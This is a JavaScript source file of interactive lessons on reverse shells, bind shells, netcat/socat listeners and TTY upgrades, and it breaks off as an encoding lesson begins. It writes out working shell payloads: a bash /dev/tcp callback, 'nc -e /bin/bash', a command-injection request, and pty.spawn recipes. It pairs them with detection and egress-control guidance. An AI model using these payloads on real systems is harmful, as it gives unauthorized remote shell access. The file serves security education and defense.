import { add, del, ITEM, cfg } from './helpers.js';

/* Reverse shell simulations. This is an educational, defensive model.
   No payload is generated for execution, no listener is opened and every
   address uses RFC 5737 documentation ranges. */

const LABELS = {
  operator: { name: 'Operator workstation', sub: 'listener · notes · authorization' },
  egress: { name: 'NAT & firewall', sub: 'egress allowed · inbound blocked' },
  relay: { name: 'Relay / public host', sub: 'VPS · listener · SSH -R' },
  defender: { name: 'Defender / EDR', sub: 'process · network · audit' },
  evidence: { name: 'Evidence & logs', sub: 'PCAP · auditd · timeline' },
  target: { name: 'Target host', sub: 'service · shell · TTY · filesystem' },
  'target.service': { name: 'Entry service', sub: 'web app · svc account' },
  'target.shell': { name: 'Shell process', sub: 'bash · service user' },
  'target.fd': { name: 'File descriptors', sub: 'socket → 0,1,2' },
  'target.tty': { name: 'PTY / TTY state', sub: 'job control · signals' },
};

export const revshellReverseCallback = {
  id: 'revshell-reverse-callback',
  title: 'Reverse callback — from service execution to an interactive shell',
  topic: 'revshell',
  layout: 'revshell',
  category: 'revshell-foundations',
  level: 'core',
  minutes: 14,
  tags: ['reverse shell', 'callback', 'file descriptors', 'socket', 'NAT', 'egress', 'process tree'],
  summary:
    'A simulated vulnerable service spawns a shell that connects out to a listener. Follow process creation, socket creation, the outbound path through NAT, descriptor duplication and the evidence the defender can see.',
  nodes: ['target', 'target.service', 'target.shell', 'target.fd', 'target.tty', 'egress', 'operator', 'defender'],
  stores: ['target', 'shellsession', 'egress', 'operator', 'defender', 'evidence'],
  nodeLabels: LABELS,
  steps: [
    {
      from: 'target.service', to: 'target.shell', badge: 'service executes a shell command', channel: 'internal',
      detail:
        'A vulnerable service passes attacker-controlled input to a command execution primitive. The resulting process is a child of the service and inherits its user, group, environment and working directory.\n\nThis is the pivot point. A web service running as `www-data` produces a `www-data` shell, not root. The process tree (`ppid`) is the first thing a defender correlates.',
      http: {
        req: 'POST /api/export HTTP/1.1\nHost: app.example.com\n\n{"format":"csv; id"}',
        res: 'service executes: /bin/sh -c "…"\nchild pid 4211 ppid 4102 user www-data',
      },
      vault: [
        add('target', ITEM.process({ id: 'proc', name: 'Shell process', meta: 'pid 4211 · ppid 4102 · www-data', value: 'pid 4211 ppid 4102 user www-data\n/bin/sh -c ...\nchild of web service' })),
        add('target', ITEM.evidence({ id: 'exec', name: 'Execution primitive', meta: 'user input reaches a command', value: 'request body contains a shell metacharacter\nservice invokes /bin/sh' })),
      ],
      tags: ['command injection', 'process ancestry', 'service account'],
    },
    {
      from: 'target.shell', to: 'target.fd', badge: 'payload opens an outbound socket', channel: 'internal',
      detail:
        'The payload creates a TCP socket and connects to the listener. Depending on the family, this is a shell redirect (`/dev/tcp`), a netcat client, a Python socket or a PowerShell TcpClient.\n\nThe socket is a file descriptor. The next step is to attach the shell’s stdin, stdout and stderr to it so the operator can interact.',
      http: {
        req: 'bash -c "… >& /dev/tcp/198.51.100.20/4443 0>&1"',
        res: 'socket created\nconnect 198.51.100.20:4443\nfd 3 open',
      },
      vault: [
        add('target', ITEM.payload({ id: 'payload', name: 'Callback payload', meta: 'bash /dev/tcp · documentation IP', value: 'bash -i >& /dev/tcp/198.51.100.20/4443 0>&1' })),
        add('target', ITEM.netconn({ id: 'outbound', name: 'Outbound socket', meta: '198.51.100.23 → 198.51.100.20:4443', value: '198.51.100.23:51544 -> 198.51.100.20:4443 SYN_SENT\nfd 3' })),
      ],
      tags: ['socket', '/dev/tcp', 'netcat', 'payload'],
    },
    {
      from: 'target.fd', to: 'egress', badge: 'outbound TCP crosses the firewall', channel: 'network',
      detail:
        'The connection leaves the target as a normal outbound TCP flow. The target’s inbound firewall rules are irrelevant to this direction; what matters is egress policy, NAT and whether the listener address is reachable.\n\nA reverse shell is popular precisely because many networks allow outbound traffic and block inbound. The defender’s control is egress filtering and flow visibility, not only an inbound port block.',
      http: {
        req: 'SYN 198.51.100.23:51544 -> 198.51.100.20:4443',
        res: 'NAT translated\nroute to listener\negress allowed by policy',
      },
      vault: [
        add('egress', ITEM.firewall({ id: 'policy', name: 'Egress policy', meta: 'TCP 4443 allowed · lab exception', value: 'allow tcp/443,8443 outbound\nexception: tcp/4443 (lab)\ndeny inbound new sessions' })),
        add('egress', ITEM.netconn({ id: 'nat', name: 'NAT translation', meta: 'target → listener', value: 'private 10.20.30.15:51544 -> public 198.51.100.23:51544\n-> 198.51.100.20:4443' })),
      ],
      tags: ['egress', 'NAT', 'outbound', 'firewall'],
    },
    {
      from: 'egress', to: 'operator', badge: 'listener accepts the callback', channel: 'network',
      detail:
        'The listener must already be running, bound to an address reachable through the path and matched to the payload transport. `nc -lvnp 4443` binds all interfaces; `nc -lvn 127.0.0.1 4443` is only reachable locally.\n\nVerify the listener with `ss -ltnp` before blaming the payload. A listener on the wrong interface looks exactly like a network problem from the target side.',
      http: {
        req: 'SYN -> listener 198.51.100.20:4443',
        res: 'listening on 0.0.0.0:4443\nconnection from 198.51.100.23:51544',
      },
      vault: [
        add('operator', ITEM.listener({ id: 'listener', name: 'TCP listener', meta: '0.0.0.0:4443 · lab only', value: 'nc -lvnp 4443\nlistening 0.0.0.0:4443\naccepted 198.51.100.23:51544' })),
      ],
      tags: ['listener', 'bind address', 'ss -ltnp'],
    },
    {
      from: 'operator', to: 'target.fd', badge: 'duplicate the socket onto 0, 1 and 2', channel: 'back',
      detail:
        'The shell’s file descriptors are rearranged so fd 0 (stdin), fd 1 (stdout) and fd 2 (stderr) all refer to the socket. In a C payload this is `dup2(sock, 0); dup2(sock, 1); dup2(sock, 2);` followed by `execve("/bin/sh", ...)`.\n\nIn a shell one-liner the redirection syntax does the same job. Without it, the shell may run but its input and output stay attached to the service or to `/dev/null`.',
      http: {
        req: 'dup2(sock, 0); dup2(sock, 1); dup2(sock, 2);\nexecve("/bin/sh", ["sh", "-i"], env);',
        res: 'fd 0 -> socket\nfd 1 -> socket\nfd 2 -> socket\nshell is interactive',
      },
      vault: [
        add('shellsession', ITEM.fd({ id: 'fd', name: 'Descriptor table', meta: '0,1,2 → same socket', value: '0 -> socket:[40211]\n1 -> socket:[40211]\n2 -> socket:[40211]\n3 -> socket:[40211] (copy kept; PTY slave later replaces 0/1/2)' })),
      ],
      tags: ['dup2', 'file descriptors', 'stdin', 'stdout', 'stderr'],
    },
    {
      from: 'operator', to: 'target.shell', badge: 'first command round trip', channel: 'back',
      detail:
        'The operator types a command; it travels over the socket to the shell’s stdin. The shell executes it and writes the result to stdout, which is the same socket. stderr also returns on the same connection.\n\nThere is no second inbound connection and no special protocol. The session is just bytes over an established TCP stream, which is why it can be tunneled through TLS or another transport.',
      http: {
        req: 'id; uname -a; pwd',
        res: 'uid=33(www-data) gid=33(www-data)\nLinux app 6.1.0 ...\n/var/www/app',
      },
      vault: [
        add('shellsession', ITEM.shell({ id: 'shell', name: 'Interactive shell', meta: 'www-data · /bin/sh', value: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)\nLinux app 6.1.0\n/var/www/app' })),
      ],
      tags: ['round trip', 'stdin', 'stdout', 'command execution'],
    },
    {
      from: 'target.shell', to: 'target.tty', badge: 'allocate a PTY for interactive use', channel: 'internal',
      detail:
        'A raw socket shell has no terminal. Programs that need a TTY — editors, `sudo`, `top`, `passwd`, interactive package managers — may fail or behave strangely. A PTY provides line discipline, job control, signals and a window size.\n\nThe upgrade is a separate step and often the difference between a usable lab session and a shell that “connects but does nothing”.',
      http: {
        req: 'python3 -c "import pty; pty.spawn(\'/bin/bash\')"',
        res: '/dev/pts/0 allocated\nTERM=xterm-256color\njob control available',
      },
      vault: [
        add('shellsession', ITEM.pty({ id: 'pty', name: 'PTY allocated', meta: '/dev/pts/0 · xterm-256color', value: 'PTY /dev/pts/0\nTERM=xterm-256color\nrows 40 · cols 120\nforeground process group active' })),
      ],
      tags: ['PTY', 'pty.spawn', 'job control', 'TERM'],
    },
    {
      from: 'target.shell', to: 'defender', badge: 'defender sees the process and the flow', channel: 'report',
      detail:
        'The defender correlates three facts: a web service spawned an unexpected shell, that shell opened an outbound connection, and the destination is not an approved service. Each fact alone can be noisy; together they are a strong signal.\n\nProcess ancestry, command line, user, socket and destination address are the minimum evidence set. Preserve them before killing the process.',
      http: {
        req: 'EDR alert: web service → shell\nnetflow: 198.51.100.23:51544 → 198.51.100.20:4443',
        res: 'correlated incident\nseverity high\nhost isolated (pending approval)',
      },
      vault: [
        add('defender', ITEM.evidence({ id: 'alert', name: 'Correlated alert', meta: 'process + network + user', value: 'pid 4211 ppid 4102 user www-data /bin/sh\noutbound tcp 4443\nparent: web service' })),
      ],
      tags: ['EDR', 'correlation', 'process tree', 'netflow'],
    },
    {
      from: 'defender', to: 'evidence', badge: 'preserve volatile state before cleanup', channel: 'report',
      detail:
        'Capture the process list, `/proc/<pid>/fd`, socket table, command line, user, parent and start time before killing the shell. If policy allows, capture a memory image and the relevant logs.\n\nThe goal is to remove the execution path, not just the visible process. A new request may spawn another shell if the vulnerable service is still running.',
      vault: [
        add('evidence', ITEM.evidence({ id: 'timeline', name: 'Incident timeline', meta: 'exec · connect · session · containment', value: '09:14:02 exec pid 4211\n09:14:03 connect 198.51.100.20:4443\n09:15:10 session observed\n09:18:00 host isolated' })),
      ],
      tags: ['forensics', 'evidence order', 'containment'],
    },
  ],
  notes: [
    'The shell runs as the service account, not as root. Privilege is inherited from the parent process.',
    'A reverse shell depends on target-initiated egress; inbound firewall rules on the target do not block it.',
    'File descriptors 0, 1 and 2 must point at the socket for the session to be interactive.',
    'A PTY is a separate capability from a socket. Without it, many interactive programs fail.',
  ],
  config: [
    cfg('Lab setup (documentation only)', [
      'Use an isolated network with no route to production. Documentation addresses are used here.',
      'Start the listener first and verify it with `ss -ltnp`; match TCP/UDP and IPv4/IPv6.',
      'Record the exact payload, listener, target user and timestamp as part of the exercise.',
      'Stop the listener and remove any test artifacts after the exercise.',
    ]),
    cfg('Defensive controls', [
      'Egress allow-list: block arbitrary outbound destinations and uncommon ports.',
      'Service accounts should not have an interactive shell or a writable home directory.',
      'EDR/auditd should record process ancestry and outbound connections.',
      'Remove shells and package managers from minimal service images where possible.',
    ]),
  ],
  pitfalls: [
    'Assuming the shell is privileged because the service is internet-facing.',
    'Binding the listener to loopback and expecting a remote target to reach it.',
    'Forgetting descriptor redirection and then blaming the network for a silent shell.',
    'Killing the shell without removing the vulnerable execution path.',
  ],
  productionChecks: [
    'Egress policy is default-deny with explicit exceptions and logging.',
    'Service accounts are unprivileged, shell-less and confined by AppArmor/SELinux or a container profile.',
    'Process and network telemetry is collected and correlated.',
    'Incident response preserves volatile evidence before containment.',
  ],
};

export const revshellBindShell = {
  id: 'revshell-bind-shell',
  title: 'Bind shell — listening on the target and the inbound problem',
  topic: 'revshell',
  layout: 'revshell',
  category: 'revshell-tunnels',
  level: 'core',
  minutes: 10,
  tags: ['bind shell', 'listener', 'inbound', 'NAT', 'firewall', 'exposure'],
  summary:
    'A bind shell reverses the direction: the target listens and the operator connects in. See why NAT and inbound firewall policy usually make this harder, and what a listening shell exposes.',
  nodes: ['target', 'target.service', 'target.shell', 'egress', 'operator', 'defender'],
  stores: ['target', 'shellsession', 'egress', 'operator', 'defender'],
  nodeLabels: LABELS,
  steps: [
    {
      from: 'target.service', to: 'target.shell', badge: 'service starts a listening shell', channel: 'internal',
      detail:
        'A bind shell makes the target listen on a port and attaches a shell to accepted connections. The process still runs as the service account and inherits its privileges.\n\nUnlike a reverse shell, no outbound callback is required. The operator must be able to reach the listening port, which is often blocked by NAT or an inbound firewall.',
      http: {
        req: 'nc -lvnp 4444 -e /bin/bash   # conceptual, lab only',
        res: 'listening on 0.0.0.0:4444\nshell attached to accepted socket',
      },
      vault: [
        add('target', ITEM.process({ id: 'proc', name: 'Listening shell', meta: 'pid 4310 · www-data', value: 'pid 4310 ppid 4102 user www-data\nnc -lvnp 4444 -e /bin/bash' })),
        add('target', ITEM.listener({ id: 'bind', name: 'Target listener', meta: '0.0.0.0:4444 · inbound', value: 'listen 0.0.0.0:4444\nattachment: shell\naccess: anyone who can reach the port' })),
      ],
      tags: ['bind shell', 'listen', 'service account'],
    },
    {
      from: 'target.shell', to: 'egress', badge: 'target listens on an inbound port', channel: 'guest',
      detail:
        'The listener is now an attack surface. If the port is reachable, anyone who connects may get a shell — not only the intended operator. There is no authentication unless the payload adds one.\n\nThis is why bind shells are common in flat labs and rare across the internet. A reverse shell keeps the target from exposing a new inbound service.',
      http: {
        req: '$ ss -ltnp | grep 4444',
        res: 'LISTEN 0 1 0.0.0.0:4444 0.0.0.0:* users:(("nc",pid=4310))',
      },
      vault: [
        add('egress', ITEM.firewall({ id: 'inbound', name: 'Inbound policy', meta: 'port 4444 blocked by default', value: 'default deny inbound\nno NAT forward for tcp/4444\nlistener unreachable from internet' })),
      ],
      tags: ['inbound', 'exposure', 'authentication'],
    },
    {
      from: 'operator', to: 'egress', badge: 'operator connects to target:4444', channel: 'network',
      detail:
        'The operator needs a route to the target’s listening port. Across NAT this requires a port forward or a jump path; across a firewall it requires an inbound allow rule.\n\nA connection timeout here is expected in most networks. That is the operational reason reverse shells dominate: egress is often easier than ingress.',
      http: {
        req: '$ nc -v target.example.com 4444',
        res: 'connect: Connection timed out\n(inbound blocked or no NAT forward)',
      },
      tags: ['NAT', 'port forward', 'timeout'],
    },
    {
      from: 'egress', to: 'target.shell', badge: 'accepted connection gets a shell', channel: 'network',
      detail:
        'If the path is open, the target accepts the TCP connection and attaches the shell to it. The operator now has a session without the target initiating anything.\n\nThe target’s logs show an inbound connection and a listening process. The operator’s source address is visible at the target unless NAT hides it.',
      http: {
        req: 'SYN -> target:4444',
        res: 'accepted connection from 198.51.100.20:51544\nshell attached',
      },
      vault: [
        add('shellsession', ITEM.shell({ id: 'shell', name: 'Inbound shell', meta: 'www-data · accepted socket', value: 'uid=33(www-data)\naccepted from 198.51.100.20\nfd 0/1/2 -> socket' })),
      ],
      tags: ['accepted', 'source address', 'session'],
    },
    {
      from: 'target.shell', to: 'operator', badge: 'command exchange over the accepted socket', channel: 'back',
      detail:
        'The interaction is the same as a reverse shell once the connection exists: bytes in, bytes out. The difference is only who initiated the TCP connection and which side is listening.\n\nDefensively, the observable is also different: a listening process on the target rather than an outbound connection from it.',
      http: {
        req: 'id; hostname',
        res: 'uid=33(www-data) gid=33(www-data)\napp',
      },
      tags: ['command exchange', 'direction', 'observable'],
    },
    {
      from: 'target.shell', to: 'defender', badge: 'defender sees a listening shell', channel: 'report',
      detail:
        'The defender sees a new listening socket owned by a service account, a shell process with no legitimate parent, and possibly an inbound connection from an unexpected source.\n\nAn inbound allow rule is a permanent exposure; a reverse shell is a temporary outbound flow. Both are serious, but the response differs.',
      vault: [
        add('defender', ITEM.evidence({ id: 'listen', name: 'Listening-shell finding', meta: 'nc · www-data · port 4444', value: 'process nc pid 4310 user www-data\nlisten 0.0.0.0:4444\nparent: web service' })),
      ],
      tags: ['detection', 'listening socket', 'service account'],
    },
    {
      from: 'operator', to: 'target.shell', badge: 'close and remove the listener', channel: 'back',
      detail:
        'Closing the session removes the current shell but not the code path that created it. Remove the vulnerable service behaviour, any persistence and the inbound rule that made the listener reachable.\n\nVerify that the port is no longer listening and that a repeat request no longer spawns a shell.',
      tags: ['cleanup', 'root cause', 'verification'],
    },
  ],
  notes: [
    'A bind shell listens on the target; a reverse shell connects out from the target.',
    'NAT and inbound firewall policy usually make bind shells harder to reach.',
    'A bind listener is unauthenticated unless the payload adds authentication; it is exposed to anyone who can connect.',
    'The shell privilege still comes from the account that started it.',
  ],
  config: [
    cfg('Direction comparison', [
      'Bind: target listens, operator connects in; requires inbound reachability.',
      'Reverse: target connects out, operator listens; requires egress reachability.',
      'Neither direction changes the need for authorization or the target user’s privileges.',
      'Defensive controls differ: inbound exposure versus egress policy.',
    ]),
  ],
  pitfalls: [
    'Thinking a bind shell is “stealthier” when it opens a new listening port.',
    'Forgetting that NAT requires an explicit port forward for inbound connections.',
    'Assuming the shell is authenticated because the port is obscure.',
    'Removing the process but leaving the vulnerable execution path.',
  ],
  productionChecks: [
    'Default-deny inbound policy is enforced at the host and network layers.',
    'Service accounts never own listening shells or unexpected listeners.',
    'New listening sockets are inventoried and alerted.',
    'The vulnerable service path is fixed, not just the visible process.',
  ],
};

export const revshellListener = {
  id: 'revshell-listener',
  title: 'Listeners — netcat, socat, rlwrap and the bind decision',
  topic: 'revshell',
  layout: 'revshell',
  category: 'revshell-listeners',
  level: 'core',
  minutes: 11,
  tags: ['listener', 'nc', 'ncat', 'socat', 'rlwrap', 'bind address', 'TLS', 'ss'],
  summary:
    'Choose a listener that matches the payload transport, bind it to the right interface and verify it before the callback. Compare netcat variants, socat, rlwrap and a TLS-wrapped listener.',
  nodes: ['target', 'operator', 'egress', 'target.shell', 'target.fd'],
  stores: ['operator', 'egress', 'target', 'shellsession', 'defender'],
  nodeLabels: LABELS,
  steps: [
    {
      from: 'operator', to: 'operator', badge: 'choose the listener family', channel: 'cli',
      detail:
        'The listener must match the payload: TCP or UDP, plain or TLS, IPv4 or IPv6, and whether it needs a PTY. `nc` is minimal; `ncat` adds TLS and connection brokering; `socat` can wrap TLS and PTYs; `rlwrap` adds line editing.\n\nThere is no universal best listener. The right choice is the one that matches the transport and the target environment.',
      http: {
        req: 'nc -lvnp 4443            # plain TCP\nncat --ssl -lvnp 4443    # TLS\nsocat TCP-LISTEN:4443,reuseaddr,fork -',
        res: 'choose one transport\nmatch the payload exactly',
      },
      tags: ['nc', 'ncat', 'socat', 'rlwrap', 'transport'],
    },
    {
      from: 'operator', to: 'operator', badge: 'bind address and firewall decision', channel: 'internal',
      detail:
        'Bind to the interface the target can reach, not automatically to every interface. `0.0.0.0` accepts on all IPv4 interfaces; `127.0.0.1` is local only; a specific address limits exposure.\n\nOn a public relay, expose only the port you intend and restrict the source if possible. A listener on `0.0.0.0` is reachable by anyone who can route to the host.',
      http: {
        req: '# lab only\nnc -lvnp 4443            # 0.0.0.0:4443\nnc -lvn 127.0.0.1 4443   # local only\nnc -lvnp 4443 -s 198.51.100.20',
        res: 'bind choice changes reachability\nfirewall must allow the chosen port',
      },
      vault: [
        add('operator', ITEM.firewall({ id: 'listener-fw', name: 'Listener exposure', meta: 'public 4443 · lab', value: 'allow tcp/4443 to 198.51.100.20\nsource restriction if possible\nstop listener after exercise' })),
      ],
      tags: ['bind', '0.0.0.0', 'loopback', 'exposure'],
    },
    {
      from: 'operator', to: 'operator', badge: 'start and verify the listener', channel: 'cli',
      detail:
        'Start the listener in one terminal and verify it in another with `ss -ltnp`. Confirm the address, port and process before sending the payload.\n\nA listener that failed to bind because the port is in use looks exactly like “the callback did not arrive”. Verification removes that uncertainty.',
      http: {
        req: '$ nc -lvnp 4443\n$ ss -ltnp | grep 4443',
        res: 'listening on [any] 4443 ...\nLISTEN 0 1 0.0.0.0:4443 0.0.0.0:* users:(("nc",pid=5120,fd=3))',
      },
      vault: [
        add('operator', ITEM.listener({ id: 'nc', name: 'nc listener', meta: '0.0.0.0:4443 · verified', value: 'nc -lvnp 4443\n0.0.0.0:4443\npid 5120 fd 3' })),
      ],
      tags: ['ss -ltnp', 'verification', 'port in use'],
    },
    {
      from: 'target.shell', to: 'egress', badge: 'payload connects to the listener', channel: 'network',
      detail:
        'The target initiates the TCP connection. The source port is ephemeral; the destination is the listener address and port. NAT may translate the source address and port.\n\nThe listener sees the translated source. If you need the original address, use an application-level identifier or a relay that preserves it.',
      http: {
        req: 'SYN target:51544 -> listener:4443',
        res: 'NAT translation applied\nlistener receives connection',
      },
      tags: ['ephemeral port', 'NAT', 'source address'],
    },
    {
      from: 'egress', to: 'operator', badge: 'accept and attach the session', channel: 'network',
      detail:
        'The listener accepts the connection and presents the payload’s shell. With plain `nc`, the session is raw and has no line editing. `rlwrap nc` adds history and editing; `socat` can attach a PTY.\n\nThe listener process owns the connection. If it exits, the session ends unless the payload reconnects.',
      http: {
        req: 'accepted connection\nsession attached to shell',
        res: 'nc: connection from 198.51.100.23\nshell prompt or command output',
      },
      vault: [
        add('operator', ITEM.shell({ id: 'session', name: 'Listener session', meta: 'raw TCP · no history', value: 'connected from 198.51.100.23:51544\nraw shell\nno line editing' })),
      ],
      tags: ['accept', 'rlwrap', 'PTY', 'session'],
    },
    {
      from: 'operator', to: 'target.shell', badge: 'first command and output', channel: 'back',
      detail:
        'Send a harmless command to confirm the round trip. If it works but interactive programs fail, the transport is fine and the TTY is missing. If nothing returns, check the listener and the payload’s descriptor redirection.\n\nSeparate transport, shell and terminal problems. They produce different symptoms.',
      http: {
        req: 'echo READY; id',
        res: 'READY\nuid=33(www-data) gid=33(www-data)',
      },
      tags: ['round trip', 'transport', 'TTY'],
    },
    {
      from: 'operator', to: 'operator', badge: 'TLS listener with a verified certificate', channel: 'cli',
      detail:
        'A TLS-wrapped listener protects the session in transit, but the payload must also speak TLS. `socat OPENSSL-LISTEN:…,cert=…,verify=…` or `ncat --ssl` can do it.\n\nCertificate verification matters. A TLS listener with no verification protects against passive observers but not against a man-in-the-middle. In a lab, use a self-signed certificate and pin it in the client if the tool supports it.',
      http: {
        req: '$ openssl req -x509 -newkey rsa:2048 -nodes -keyout lab.key -out lab.crt -days 1 -subj "/CN=lab-listener"\n$ socat OPENSSL-LISTEN:4443,reuseaddr,cert=lab.crt,key=lab.key,verify=0 -',
        res: 'TLS listener ready\npayload must use OpenSSL or Ncat --ssl',
      },
      tags: ['TLS', 'openssl', 'socat', 'certificate verification'],
    },
    {
      from: 'operator', to: 'defender', badge: 'listener logs and flow record', channel: 'report',
      detail:
        'A listener on a public host is an exposed service. Keep logs of connections, source addresses and bytes. On the target side, the outbound flow is the matching evidence.\n\nStop the listener after the exercise. A forgotten listener is a permanent remote-access endpoint.',
      vault: [
        add('defender', ITEM.evidence({ id: 'flow', name: 'Listener connection record', meta: 'source · time · bytes', value: '2026-12-03T09:40:12Z accept 198.51.100.23:51544\nbytes_in 842 · bytes_out 1290\nlistener stopped 09:52Z' })),
      ],
      tags: ['logging', 'cleanup', 'exposure'],
    },
  ],
  notes: [
    'The listener must be running and verified before the payload starts.',
    'Bind address is a security decision, not just a connectivity setting.',
    'A TLS listener without peer verification protects confidentiality but not authenticity.',
    'Raw `nc` has no line editing or job control; `rlwrap` and a PTY improve usability.',
  ],
  config: [
    cfg('Listener checklist', [
      'Transport matches the payload: TCP/UDP, plain/TLS, IPv4/IPv6.',
      'Bind address is explicit; loopback unless remote access is required.',
      '`ss -ltnp` confirms the address, port and process.',
      'The firewall permits only the intended source and port.',
      'The listener is stopped and removed after the exercise.',
    ]),
  ],
  pitfalls: [
    'Starting the payload before the listener.',
    'Binding to loopback and expecting a remote target to connect.',
    'Using a TLS listener with verification disabled and calling it secure.',
    'Leaving the listener running after the exercise.',
  ],
  productionChecks: [
    'Public listeners are inventoried, authenticated and rate-limited.',
    'Egress and ingress policy match the intended direction.',
    'Listener and target flow logs are retained.',
    'Temporary listeners are removed by a documented cleanup step.',
  ],
};

export const revshellTtyUpgrade = {
  id: 'revshell-tty-upgrade',
  title: 'TTY upgrade — job control, raw mode and terminal state',
  topic: 'revshell',
  layout: 'revshell',
  category: 'revshell-listeners',
  level: 'advanced',
  minutes: 11,
  tags: ['PTY', 'TTY', 'stty', 'job control', 'Ctrl-Z', 'pty.spawn', 'TERM', 'terminal size'],
  summary:
    'A raw socket shell is not a terminal. Allocate a PTY, background the shell, set raw mode, return to the foreground and restore TERM and window size. Learn what each step actually changes.',
  nodes: ['target', 'operator', 'target.shell', 'target.tty', 'target.fd', 'defender'],
  stores: ['operator', 'shellsession', 'target', 'defender'],
  nodeLabels: LABELS,
  steps: [
    {
      from: 'operator', to: 'target.shell', badge: 'raw shell: no job control', channel: 'back',
      detail:
        'The socket shell can run simple commands, but Ctrl-C may kill the whole session, Ctrl-Z may do nothing, and editors or `sudo` may complain about a missing terminal.\n\nThe shell is connected to a socket, not a PTY. The kernel has no terminal line discipline to generate signals or manage foreground process groups.',
      http: {
        req: 'tty; echo $TERM; stty -a',
        res: 'not a tty\nTERM=dumb or unset\nstty: standard input: not a tty',
      },
      tags: ['not a tty', 'job control', 'signals', 'TERM'],
    },
    {
      from: 'target.shell', to: 'target.tty', badge: 'allocate a PTY', channel: 'internal',
      detail:
        'A PTY pair gives the shell a terminal. The Python `pty.spawn` recipe forks a child connected to a pseudo-terminal and relays bytes between the socket and the PTY.\n\nAlternatives include `script -qc /bin/bash /dev/null` and a dedicated tool such as `socat` with `pty,raw,echo=0`. The goal is the same: a terminal-backed shell.',
      http: {
        req: 'python3 -c "import pty; pty.spawn(\'/bin/bash\')"',
        res: 'PTY allocated\n/bin/bash running under /dev/pts/0',
      },
      vault: [
        add('shellsession', ITEM.pty({ id: 'pty', name: 'PTY allocated', meta: '/dev/pts/0 · python pty.spawn', value: 'PTY /dev/pts/0\nchild /bin/bash\nrelay between socket and PTY' })),
      ],
      tags: ['pty.spawn', 'script', 'socat', 'PTY'],
    },
    {
      from: 'operator', to: 'target.tty', badge: 'Ctrl-Z and stty raw -echo', channel: 'back',
      detail:
        'The local terminal is still in cooked mode. To pass control characters through to the remote PTY, background the local SSH/session, set the local terminal raw and disable local echo, then return to the foreground.\n\nThis is local terminal state, not remote shell state. Confusing the two is the usual reason the recipe “does not work”.',
      http: {
        req: 'Ctrl-Z\nstty raw -echo\nfg',
        res: 'local terminal: raw, echo off\nremote PTY receives control characters',
      },
      tags: ['stty raw', 'echo', 'Ctrl-Z', 'fg'],
    },
    {
      from: 'target.tty', to: 'target.tty', badge: 'reset the remote terminal', channel: 'internal',
      detail:
        'After raw mode, the remote terminal may be in a strange state. `reset` or `stty sane` restores sane line settings. Set `TERM` to a value that exists in the target’s terminfo database.\n\nIf `TERM` is wrong, full-screen programs fail with “unknown terminal” or draw garbage. `xterm-256color` is a common safe choice.',
      http: {
        req: 'reset\nexport TERM=xterm-256color',
        res: 'terminal reset\nTERM=xterm-256color',
      },
      tags: ['reset', 'stty sane', 'TERM', 'terminfo'],
    },
    {
      from: 'target.tty', to: 'operator', badge: 'set rows and columns', channel: 'back',
      detail:
        'A PTY has a window size. If it is 0×0 or the wrong size, prompts wrap badly and full-screen tools break. `stty rows 40 cols 120` sets it; `stty size` reads it.\n\nIn an SSH session the client sends the size. In a socket shell it is often missing, so set it explicitly after the PTY upgrade.',
      http: {
        req: 'stty size\nstty rows 40 cols 120\nstty size',
        res: '0 0\n40 120',
      },
      tags: ['rows', 'cols', 'window size', 'SIGWINCH'],
    },
    {
      from: 'target.tty', to: 'target.shell', badge: 'job control and signals work', channel: 'internal',
      detail:
        'With a PTY, Ctrl-C sends SIGINT to the foreground process group, Ctrl-Z sends SIGTSTP and `fg`/`bg` work. The shell now behaves like a normal terminal session.\n\nThis is also a detection signal: a PTY allocation by a web service account is unusual and can be logged.',
      http: {
        req: 'sleep 60\nCtrl-C\necho still alive',
        res: 'SIGINT delivered to sleep, not to the shell\nstill alive',
      },
      vault: [
        add('shellsession', ITEM.pty({ id: 'jobcontrol', name: 'Job control', meta: 'foreground pgid · signals', value: 'Ctrl-C -> SIGINT to fg pgid\nCtrl-Z -> SIGTSTP\nfg/bg available' })),
      ],
      tags: ['SIGINT', 'SIGTSTP', 'foreground process group', 'job control'],
    },
    {
      from: 'target.tty', to: 'defender', badge: 'PTY allocation is observable', channel: 'report',
      detail:
        'A service account allocating a PTY, spawning a shell and accepting a socket is a high-fidelity signal. Correlate it with the parent service and the outbound flow.\n\nDo not rely on terminal state alone; legitimate automation can allocate a PTY, but rarely from a web worker.',
      vault: [
        add('defender', ITEM.evidence({ id: 'ptyalert', name: 'PTY allocation finding', meta: 'web worker → pty → shell', value: 'pid 4211 ppid 4102 user www-data\npty /dev/pts/0\nchild /bin/bash' })),
      ],
      tags: ['detection', 'PTY', 'service account'],
    },
    {
      from: 'operator', to: 'target.tty', badge: 'restore local terminal state', channel: 'back',
      detail:
        'When the session ends, run `stty sane` locally if your terminal is still raw. Close the PTY and the socket cleanly; a killed session can leave the local terminal in raw mode with no echo.\n\nRecord the steps used so the exercise is reproducible and so the local terminal state is restored deliberately.',
      tags: ['cleanup', 'stty sane', 'local state'],
    },
  ],
  notes: [
    'A socket is not a terminal. A PTY is a kernel object that provides terminal semantics.',
    'Ctrl-Z, `stty raw -echo` and `fg` change local terminal state; `reset` and `TERM` affect the remote shell.',
    'Set rows and columns explicitly when the PTY has no inherited window size.',
    'PTY allocation by a service account is a useful detection signal.',
  ],
  config: [
    cfg('TTY upgrade sequence (lab)', [
      'Allocate a PTY: `python3 -c "import pty; pty.spawn(\'/bin/bash\')"`.',
      'Background locally with Ctrl-Z, then `stty raw -echo`, then `fg`.',
      'On the remote shell: `reset`, `export TERM=xterm-256color`, `stty rows 40 cols 120`.',
      'Verify with `tty`, `stty size` and an interactive program.',
      'Restore the local terminal with `stty sane` when finished.',
    ]),
  ],
  pitfalls: [
    'Running `stty raw -echo` on the remote shell instead of the local terminal.',
    'Forgetting `reset` after raw mode and blaming the shell for a broken display.',
    'Leaving TERM unset and then assuming full-screen tools are incompatible.',
    'Killing the session without restoring the local terminal.',
  ],
  productionChecks: [
    'PTY allocation and shell spawning by service accounts are alerted.',
    'Service images omit interactive shells and terminal tools where possible.',
    'Terminal state and window size are part of the lab runbook.',
    'Session cleanup restores the local terminal and closes the listener.',
  ],
};

export const revshellEncoding = {
  id: 'revshell-encoding',
  title: 'Encoding — quoting layers, base64 and PowerShell UTF-16LE',
  topic: 'revshell',
  layout: 'revshell',
  category: 'revshell-listeners',
  level: 'advanced',
  minutes: 12,
  tags: ['base64', 'encoding', 'quoting', 'PowerShell', 'EncodedCommand', 'UTF-16LE', 'URL encoding'],
  summary:
